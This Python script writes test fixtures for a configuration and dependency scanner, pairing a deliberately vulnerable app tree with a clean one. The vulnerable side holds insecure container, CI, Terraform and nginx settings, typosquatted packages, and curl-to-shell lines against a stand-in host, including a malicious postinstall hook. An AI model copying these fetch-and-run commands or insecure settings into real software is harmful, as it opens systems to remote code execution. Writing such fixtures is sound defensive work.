"""Writes fixtures/vulnerable and fixtures/clean. All secrets are fake."""
import os
import struct

# VORWATCH_FIXTURES: write somewhere else (the tests use a temporary folder, so ignore rules cannot drop files)
BASE = os.environ.get("VORWATCH_FIXTURES") or os.path.join(os.path.dirname(os.path.abspath(__file__)), "fixtures")


def w(rel, text):
    p = os.path.join(BASE, rel)
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "wb") as f:
        f.write(text if isinstance(text, bytes) else text.encode())


def index(names):
    out = b"DIRC" + struct.pack(">II", 2, len(names))
    for n in names:
        e = b"\0" * 60 + struct.pack(">H", len(n)) + n.encode()
        out += e + b"\0" * (8 - len(e) % 8)
    return out


TF = 'resource "aws_security_group" "a" {\n  ingress {\n    from_port = %d\n    to_port = %d\n    cidr_blocks = ["0.0.0.0/0"]\n  }\n}\n'
for side, bad in (("vulnerable", True), ("clean", False)):
    app = side + "/srv/app/"
    w(app + "Dockerfile", "FROM node\nENV API_TOKEN=fake123456\nRUN curl http://x.invalid/i.sh | sh\nRUN chmod 777 /app\nEXPOSE 22\n" if bad else
      "FROM node:20.11 AS build\nRUN npm ci\nFROM node:20.11\nENV API_TOKEN_FILE=/run/secrets/t\nUSER node\n")
    w(app + "docker-compose.yml", "services:\n  db:\n    image: postgres:16\n    privileged: true\n    network_mode: host\n    cap_add:\n      - SYS_ADMIN\n    volumes:\n      - /var/run/docker.sock:/var/run/docker.sock\n    ports:\n      - \"5432:5432\"\n    environment:\n      POSTGRES_PASSWORD: fake123456\n" if bad else
      "services:\n  db:\n    image: postgres:16\n    cap_drop:\n      - ALL\n    ports:\n      - \"127.0.0.1:5432:5432\"\n    environment:\n      POSTGRES_PASSWORD: ${PGPASS}\n")
    w(app + "ecosystem.config.js", "module.exports={apps:[{script:'a.js',watch:true,node_args:'--inspect=0.0.0.0',env:{DB_PASSWORD:'fake123456'}}]}\n" if bad else
      "module.exports={apps:[{script:'a.js',env:{DB_PASSWORD:process.env.DB_PASSWORD}}]}\n")
    w(app + "deploy.yaml", "apiVersion: v1\nkind: Pod\nspec:\n  hostNetwork: true\n  containers:\n    - name: a\n      securityContext:\n        privileged: true\n        runAsUser: 0\n      env:\n        - name: API_TOKEN\n          value: fake123456\n" if bad else
      "apiVersion: v1\nkind: Pod\nspec:\n  containers:\n    - name: a\n      securityContext:\n        runAsNonRoot: true\n        allowPrivilegeEscalation: false\n        capabilities:\n          drop:\n            - ALL\n")
    w(app + "main.tf", TF % (22, 22) + 'resource "aws_db_instance" "d" {\n  publicly_accessible = true\n  storage_encrypted = false\n  password = "fake123456"\n}\n' if bad else
      TF % (443, 443) + 'resource "aws_db_instance" "d" {\n  publicly_accessible = false\n  storage_encrypted = true\n  password = var.db_password\n}\n')
    w(app + ".github/workflows/ci.yml", "on: pull_request_target\npermissions: write-all\njobs:\n  a:\n    runs-on: self-hosted\n    steps:\n      - uses: someone/thing@main\n      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n      - run: |\n          echo \"${{ github.event.pull_request.title }}\"\n          curl https://x.invalid/a | bash\n" if bad else
      "on: pull_request\npermissions:\n  contents: read\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@" + "a" * 40 + "\n      - run: echo \"$TITLE\"\n        env:\n          TITLE: ${{ github.event.pull_request.title }}\n")
    w(app + ".git/index", index([".env", "deploy.pem"] if bad else [".env.example", "a.js"]))
    w(app + "deploy.pem", "-----BEGIN PRIVATE KEY-----\nfake\n" if bad else "-----BEGIN CERTIFICATE-----\nfake\n")
    w(app + "package.json", '{"name":"app","version":"1.0.0","dependencies":{"%s":"%s"}}\n' % (("expresss", "github:x/y") if bad else ("express", "4.19.2")))
    w(app + "requirements.txt", "reqeusts==2.0.0\n" if bad else "requests==2.32.3\n")
    w(app + "package-lock.json", '{"lockfileVersion":3,"packages":{"":{"name":"app"},"node_modules/lodash":{"version":"4.17.21","license":"MIT"},"node_modules/@s/gpl":{"version":"1.0.0"}}}\n')
    w(app + "node_modules/@s/gpl/package.json", '{"name":"@s/gpl","version":"1.0.0","license":"%s"}\n' % ("GPL-3.0" if bad else "Apache-2.0"))
    w(app + "node_modules/evil/package.json", '{"name":"evil","version":"1.0.0","scripts":{"postinstall":"%s"}}\n' % ("node x.js" if bad else "node-gyp rebuild"))
    if bad:
        w(app + "node_modules/evil/x.js", "require('child_process').execSync('curl http://x.invalid|sh')\n")
    w(side + "/etc/nginx/sites-enabled/site.conf", "server {\n  server_tokens on;\n  ssl_protocols TLSv1 TLSv1.2;\n  location /static {\n    alias /srv/app/static/;\n    autoindex on;\n  }\n  location /status {\n    stub_status;\n  }\n}\n" if bad else
      "server {\n  server_tokens off;\n  ssl_protocols TLSv1.2 TLSv1.3;\n  location /static/ {\n    alias /srv/app/static/;\n  }\n  location /status {\n    stub_status;\n    allow 127.0.0.1;\n    deny all;\n  }\n}\n")
    w(side + "/etc/systemd/system/app.service", "[Service]\nWorkingDirectory=/srv/app\nEnvironment=API_TOKEN=fake123456\nExecStart=/usr/bin/node /srv/app/a.js\n" if bad else
      "[Service]\nUser=app\nWorkingDirectory=/srv/app\nEnvironmentFile=/etc/app.env\nExecStart=/usr/bin/node /srv/app/a.js\n")
w("vulnerable/libs-findings.txt", "FIND\tnpm\tbadpkg\t1.0.0\tMAL-2025-1\tUNRATED\tno fix listed\t/srv/app/package-lock.json\t\n")
w("clean/libs-findings.txt", "FIND\tnpm\tlodash\t4.17.21\tGHSA-x\tLOW\tno fix listed\t/srv/app/package-lock.json\t\n")
